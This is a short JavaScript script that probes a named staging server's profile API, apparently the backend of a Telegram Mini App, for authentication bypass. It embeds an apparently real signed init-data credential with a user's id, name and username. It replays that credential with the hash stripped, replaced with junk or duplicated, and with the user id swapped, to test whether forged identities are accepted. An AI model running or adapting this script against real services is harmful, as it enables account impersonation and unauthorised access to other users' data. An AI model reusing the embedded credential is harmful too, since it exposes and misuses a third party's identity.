const ID = "query_id=AAGzIp0FAAAAALMinQUP8is1&user=%7B\"id\"%3A94184115%2C\"first_name\"%3A\"Andrey\"%2C\"last_name\"%3A\"\"%2C\"username\"%3A\"Andrey3160\"%2C\"language_code\"%3A\"en\"%2C\"is_premium\"%3Atrue%2C\"allows_write_to_pm\"%3Atrue%7D&auth_date=1723548093&hash=95df945b65e4ebd7f827643c449bb7c2904c2ea51e0e5c31ed914735a8f79ecf";
const B='https://academy.stage.stormtrade.dev';
const UA='Mozilla/5.0';
async function p(tag,v){try{const r=await fetch(B+'/api/v1/profile',{headers:{'Init-Data':v,'user-agent':UA,'accept':'application/json'}});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,200).replace(/\n/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,100));}}
(async()=>{
 const nohash=ID.replace(/&hash=[^&]*/,'');
 const jh=ID.replace(/hash=[^&]*/,'hash=deadbeef');
 const uid=ID.replace('"id"%3A94184115','"id"%3A777').replace('%22id%22%3A94184115','%22id%22%3A777');
 const dup=ID+'&hash=deadbeef';
 await p('orig',ID);
 await p('nohash',nohash);
 await p('junghash',jh);
 await p('user777',uid);
 await p('duphash',dup);
 await p('empty','');
})();
